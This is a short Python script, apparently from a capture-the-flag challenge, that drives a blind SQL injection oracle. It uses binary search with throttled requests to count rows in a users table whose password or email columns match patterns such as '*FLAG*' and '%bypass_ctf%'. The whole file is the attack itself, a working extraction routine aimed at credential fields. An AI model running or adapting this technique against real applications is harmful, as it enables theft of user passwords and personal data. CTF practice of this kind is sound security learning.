import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    r=S.oracle(c); time.sleep(0.45); return r
def count(cond, hi=20000):
    lo=0
    while lo<hi:
        mid=(lo+hi)//2
        if o(f"({cond})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
tests=[
 ("pw GLOB *bypass*", "SELECT count(*) FROM users WHERE password GLOB '*bypass*'"),
 ("pw LIKE %bypass_ctf%", "SELECT count(*) FROM users WHERE password LIKE '%bypass_ctf%'"),
 ("pw LIKE %flag%", "SELECT count(*) FROM users WHERE password LIKE '%flag%'"),
 ("pw GLOB *FLAG*", "SELECT count(*) FROM users WHERE password GLOB '*FLAG*'"),
 ("pw GLOB *BYPASS*", "SELECT count(*) FROM users WHERE password GLOB '*BYPASS*'"),
 ("email GLOB *BYPASS*", "SELECT count(*) FROM users WHERE email GLOB '*BYPASS*'"),
 ("email GLOB *FLAG*", "SELECT count(*) FROM users WHERE email GLOB '*FLAG*'"),
 ("email GLOB *CTF*", "SELECT count(*) FROM users WHERE email GLOB '*CTF*'"),
 ("email GLOB *b* lowercase?", "SELECT count(*) FROM users WHERE email GLOB '*bypass*'"),
 ("email GLOB *flag*", "SELECT count(*) FROM users WHERE email GLOB '*flag*'"),
]
for name,q in tests:
    print(name,"=",count(q),flush=True)
